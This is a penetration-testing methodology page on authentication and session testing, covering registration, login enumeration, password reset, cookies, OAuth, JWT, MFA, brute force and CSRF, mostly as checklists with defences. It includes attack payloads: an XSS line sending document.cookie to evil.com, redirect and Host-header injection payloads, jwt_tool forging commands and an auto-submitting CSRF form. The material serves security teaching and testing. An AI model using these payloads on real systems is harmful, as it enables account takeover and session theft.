---
title: "Phase 4 - Authentication & Session Testing"
tags:
  - methodology
  - authentication
  - session-management
  - oauth
  - jwt
  - csrf
phase: 4
created: 2026-05-27
status: active
---

# Phase 4 - Authentication & Session Testing

## Purpose

Authentication is the front door of any application. Weaknesses here often lead to account takeover - one of the highest-impact vulnerability classes. Test every authentication mechanism thoroughly.


## 4.1 Registration Testing

**Questions to ask:**

- What input is accepted at registration? Where is it reflected later?
- Can I register with a `@target.com` email? (may grant special privileges)
- What characters are allowed in name/username fields?
- Is email verification enforced?

```
Checklist:
[ ] Register with target's own domain email (e.g., test@target.com)
    → May bypass verification or grant admin privileges
[ ] Test special characters in all fields: < > " ' ; -- %00 %0d %0a
[ ] Test Unicode characters in name fields
[ ] Upload a photo during registration - test file upload restrictions
[ ] Check where registration fields are reflected (profile, emails, mobile app)
[ ] Revisit the registration page while authenticated - does it redirect?
    → Can you control the redirect parameter?
[ ] Test: myemail%00@email.com - does it register as myemail@email.com?
[ ] Check if mobile app registration uses different validation
```

> **ZSeano's tip:** I've found stored XSS by importing a Facebook album named `<script>alert(0)</script>`. Always test social login import flows.


## 4.2 Login Testing

### Username Enumeration (WSTG-IDNT-04)

> Source: Jamie O'Hare Abertay Web App Hacking Lab

Username enumeration lets an attacker build a confirmed list of valid accounts before attempting passwords. Look for:

- **Different error messages** — "Invalid username" vs "Invalid password"
- **Different HTTP status codes** — 200 vs 403 for valid vs invalid users
- **Timing side channels** — valid accounts may take longer (bcrypt hash comparison) even when error text is identical
- **Response size differences** — subtle byte-count differences in otherwise identical responses

All authentication failure responses should return the same message, status code, and take the same time to respond. Constant-time comparison matters.

Confirmed account lists dramatically improve the success rate of credential stuffing and targeted brute-force attacks. In production, account lockout, CAPTCHA, and rate limiting all become more critical once valid accounts are known.

```
Checklist:
[ ] Test for username enumeration (different error messages for valid vs invalid users)
[ ] Test: myemail%00@email.com - does it log in as myemail@email.com?
[ ] Check for redirect parameter on login page
    → Common names: returnUrl, goto, return_url, returnUri, cancelUrl, back, returnTo, next
[ ] Test redirect parameter for open redirect
[ ] Test OAuth login flows (see 4.5)
[ ] Check if mobile login flow differs from desktop
[ ] Test for rate limiting on login (brute force protection)
[ ] Test for account lockout behavior
[ ] Check if login works with different country TLDs
```

**Redirect parameter testing:**

```bash
# Try common redirect parameter names even if not visible in the URL
https://target.com/login?returnUrl=https://evil.com
https://target.com/login?goto=https://evil.com
https://target.com/login?next=https://evil.com
https://target.com/login?redirect=https://evil.com
https://target.com/login?return=https://evil.com
```


## 4.3 Password Reset Testing

```
Checklist:
[ ] Is the reset token long and random? (test for predictability)
[ ] Does the reset token expire?
[ ] Can the reset token be used more than once?
[ ] Test Host header injection:
    → Change Host: to evil.com - does the reset email link point to evil.com?
[ ] Test for IDOR in reset flow:
    → Does the request contain a user ID? Try changing it.
[ ] Test for HPP (HTTP Parameter Pollution):
    → email=victim@target.com&email=attacker@target.com
[ ] Is there rate limiting on reset requests?
[ ] Does the reset link work after the password has been changed?
```

**Host header injection for password reset:**

```http
POST /reset-password HTTP/1.1
Host: evil.com
...
email=victim@target.com
```

If the application trusts the Host header to build the reset link, the victim receives an email with a link to `evil.com/reset?token=...` - token leaked to attacker.


## 4.4 Session Management Testing (OWASP WSTG 4.6)

### Session Lifecycle

> Source: Jamie O'Hare Abertay Web App Hacking Lab

Sessions are **server-side** — the cookie is just a lookup key. The full lifecycle:

```
POST /login → credentials verified
 → token = crypto.randomBytes(24).toString('hex')
 → sessions.set(token, { userId, createdAt, expiresAt, active: true })
 → Set-Cookie: session_id=<token>; SameSite=Lax; Max-Age=1800

GET /profile → browser automatically attaches Cookie: session_id=<token>
 → server looks up token in session store to identify user

POST /logout → sessions.get(token).active = false (server invalidates)
 → Set-Cookie: session_id=; Max-Age=0 (browser deletes cookie)
```

Logout must invalidate the session **on the server** — deleting the client cookie alone leaves the token replayable by an attacker who captured it.

**Observing sessions in DevTools / Burp:**

| Where | What you see |
|---|---|
| Network → POST /login → Response Headers | `Set-Cookie: session_id=<token>` |
| Application → Cookies | Full cookie value, flags (HttpOnly, Secure, SameSite) |
| Network → GET /profile → Request Headers | `Cookie: session_id=<token>` |
| Network → POST /logout → Response Headers | `Set-Cookie: session_id=; Max-Age=0` |

Burp HTTP History gives you a persistent, searchable log of every request/response. Right-click any request → Send to Repeater to replay with a modified cookie (session fixation / token replay testing).

### Cookie Analysis

```bash
# Inspect cookies in Burp or browser DevTools
# Check for:
# - Secure flag (only sent over HTTPS)
# - HttpOnly flag (not accessible via JavaScript)
# - SameSite attribute (CSRF protection)
# - Domain scope (too broad?)
# - Expiration (session vs persistent)

# Example of a well-configured session cookie:
Set-Cookie: session=abc123; Secure; HttpOnly; SameSite=Strict; Path=/
```

**Cookie flags checklist:**

```
[ ] Secure flag present?
[ ] HttpOnly flag present?
[ ] SameSite=Strict or Lax?
[ ] Is the session token sufficiently random? (check entropy)
[ ] Does the session expire after logout?
[ ] Does the session expire after inactivity?
[ ] Is the same session token reused after login? (session fixation)
```

### Cookie Attribute Weaknesses

> Source: Jamie O'Hare Abertay Web App Hacking Lab

Each missing cookie attribute enables a specific attack class:

| Missing Attribute | Attack Enabled | Example |
|---|---|---|
| `HttpOnly` | XSS steals cookie via `document.cookie` | `<script>fetch('https://evil.com?c='+document.cookie)</script>` |
| `Secure` | Network interception over HTTP | Packet capture on same Wi-Fi reads cookie in plaintext |
| `SameSite` | CSRF — cross-site requests carry the cookie | `<img src="https://target.com/delete?id=123">` triggers authenticated action |

**Why "mostly HTTPS" is not enough for the Secure flag:**

Even if a site enforces HTTPS on most pages, a single HTTP request to the same domain leaks the cookie:
- An HTTP redirect before the HTTPS upgrade
- A mixed-content resource (image, script loaded over HTTP)
- An HTTP link clicked from an email or another site
- An HTTP favicon or health-check endpoint

Pair `Secure` with HSTS to prevent the browser from ever making plain HTTP requests to the domain.

**Where to spot cookie attributes:**

| Tool | Where to look |
|---|---|
| DevTools Network | POST /login → Response Headers → Set-Cookie |
| DevTools Application | Application → Cookies → session_id → flags columns |
| Burp HTTP History | POST /login → Response tab → headers |
| Burp Cookie Jar | Proxy → Options → Cookie Jar |

### Session Fixation

```
1. Get a session token before logging in (unauthenticated)
2. Log in
3. Check if the session token changed after login
   → If it's the same token, session fixation is possible
```

### Session After Logout

```
1. Log in and capture your session token
2. Log out
3. Replay a request with the old session token
   → If it still works, sessions are not properly invalidated
```


## 4.5 OAuth & SSO Testing

OAuth is complex and frequently misconfigured. This is a high-value area.

```
Checklist:
[ ] Is the state parameter present and validated? (CSRF protection)
[ ] Is the redirect_uri validated strictly?
    → Try: redirect_uri=https://evil.com
    → Try: redirect_uri=https://target.com.evil.com
    → Try: redirect_uri=https://target.com/callback/../../../evil.com
[ ] Can you leak the authorization code/token via open redirect?
    → Find an open redirect on target.com, use it as redirect_uri
[ ] What happens if you click "Cancel" on the OAuth consent page?
    → Is a token still generated?
[ ] Does the token have more permissions than the scope requested?
[ ] Is the token invalidated when the user disconnects the app?
[ ] Are popular CDN domains whitelisted as redirect_uri?
    → Try: amazonaws.com, *.aws.amazon.com, localhost
```

**Token leakage via open redirect chain:**

```
1. Find open redirect: https://target.com/redirect?url=https://evil.com
2. Use it as redirect_uri in OAuth flow:
   https://target.com/oauth/authorize?client_id=123
   &redirect_uri=https://target.com/redirect?url=https://evil.com
   &response_type=token
3. When victim authorizes, token is sent to evil.com in the URL fragment
```


## 4.6 JWT Testing

```bash
# Decode a JWT (no verification)
echo "eyJ..." | cut -d. -f2 | base64 -d 2>/dev/null | jq

# Test algorithm confusion: RS256 → HS256
# Take the public key, sign a modified token with it using HS256
# Tool: jwt_tool
python3 jwt_tool.py <token> -X a   # Algorithm confusion
python3 jwt_tool.py <token> -X n   # None algorithm attack
python3 jwt_tool.py <token> -C -d /path/to/wordlist.txt  # Crack weak secret

# Test "alg: none" attack
# Modify header to {"alg":"none"}, remove signature, keep trailing dot
```

**JWT checklist:**

```
[ ] Is the algorithm "none" accepted?
[ ] Is RS256 vulnerable to HS256 confusion?
[ ] Is the secret weak enough to crack?
[ ] Are claims validated server-side? (exp, iss, aud)
[ ] Can you modify the payload and re-sign?
[ ] Is the kid (key ID) parameter injectable?
```


## 4.7 Multi-Factor Authentication Testing

```
Checklist:
[ ] Can you bypass MFA by directly accessing post-login URLs?
[ ] Is there rate limiting on MFA code submission?
[ ] Can you reuse a previously used MFA code?
[ ] Does the MFA code expire quickly enough?
[ ] Can you use a code from one account on another account?
[ ] Is there a backup code mechanism? How is it secured?
[ ] Can you skip MFA enrollment entirely?
```


## 4.8 Brute Force & Password Space

> Source: Jamie O'Hare Abertay Web App Hacking Lab

**The formula:** `combinations = charset_size ^ length`

| Policy | Charset | Space |
|---|---|---|
| 4-digit PIN | 10 | 10,000 |
| 6-char lowercase | 26 | 308,915,776 |
| 8-char alphanumeric | 62 | 218,340,105,584,896 |
| 8-char with symbols | 95 | 6,634,204,312,890,625 |
| 12-char with symbols | 95 | 540,360,087,662,636,962,890,625 |

**Attack speed reference:**

| Context | Speed | 10k passwords exhausted in |
|---|---|---|
| Online, no rate limit | ~100 req/s | 100 seconds |
| Online, mild rate limit | ~5 req/s | 33 minutes |
| Offline (MD5, 1 GPU) | ~10 billion/s | < 1 µs |
| Offline (bcrypt, 1 GPU) | ~10,000/s | 1 second |

**Key points:**
- Each additional character multiplies the space by the charset size — length matters exponentially more than charset size
- NIST SP 800-63B recommends minimum 8 characters; discourages complexity rules in favour of length and breach checking
- Password space is a theoretical upper bound — human password choice collapses the effective space dramatically (dictionary words, patterns, dates)
- A large password space only provides real protection when combined with appropriate hashing (bcrypt, Argon2) and rate limiting


## 4.9 Type Coercion & Mass Assignment on Login

> Source: Jamie O'Hare Abertay Web App Hacking Lab

When sending JSON to a login endpoint, you control field names and data types — not just values. Servers often process every field in a JSON body, including fields the normal login form never sends.

**Attack vectors:**
- Add privilege fields: `{"username":"test", "password":"test", "isAdmin": true, "role": "admin"}`
- Exploit type coercion: JavaScript `==` coerces types, so `password == true` can evaluate unexpectedly

**Defences:**
- Always use `===` with explicit `typeof` checks
- Never trust client-supplied privilege fields like `isAdmin` or `role`
- Hash passwords with bcrypt — never compare plaintext
- Validate and reject unexpected data types before any comparison


## 4.10 CSRF Testing

CSRF forces authenticated users to perform actions without their knowledge.

```
Checklist:
[ ] Is a CSRF token present on state-changing requests?
[ ] What happens if you send a blank CSRF token?
[ ] What happens if you send a token of the same length but different value?
[ ] What happens if you remove the CSRF token entirely?
[ ] Is the Referer header checked instead of a token?
    → Try: <meta name="referrer" content="no-referrer">
    → Try: https://target.com.evil.com as Referer
[ ] Is SameSite cookie attribute set? (mitigates CSRF)
[ ] Test sensitive actions: email change, password change, account deletion
```

**CSRF PoC template:**

```html
<html>
  <body>
    <form action="https://target.com/account/update-email" method="POST">
      <input type="hidden" name="email" value="attacker@evil.com" />
      <input type="submit" value="Submit" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

> **ZSeano's tip:** Where there's a filter, there's usually a bypass. If they check the Referer header, try sending no Referer at all - sometimes the check only runs if the header is present.


## 4.11 Authentication Testing Checklist

- [ ] Registration: special chars, target domain email, null bytes
- [ ] Login: username enumeration, redirect params, rate limiting
- [ ] Password reset: Host header injection, token reuse, IDOR
- [ ] Sessions: cookie flags, fixation, post-logout invalidation
- [ ] OAuth: state param, redirect_uri validation, token leakage
- [ ] JWT: none algorithm, algorithm confusion, weak secret
- [ ] MFA: bypass, rate limiting, code reuse
- [ ] CSRF: token validation, Referer bypass, SameSite


## Decision Points

| Finding                           | Next Action                                  |
| --------------------------------- | -------------------------------------------- |
| Open redirect found               | Chain with OAuth for token leakage           |
| CSRF on email change              | Chain with XSS for account takeover          |
| Session not invalidated on logout | Report as session management flaw            |
| JWT with weak secret              | Forge admin token, test privilege escalation |
| MFA bypass possible               | Combine with credential stuffing scenario    |

→ Proceed to **[Phase 5 - Authorization & Access Control Testing](./05-authorization.md)**
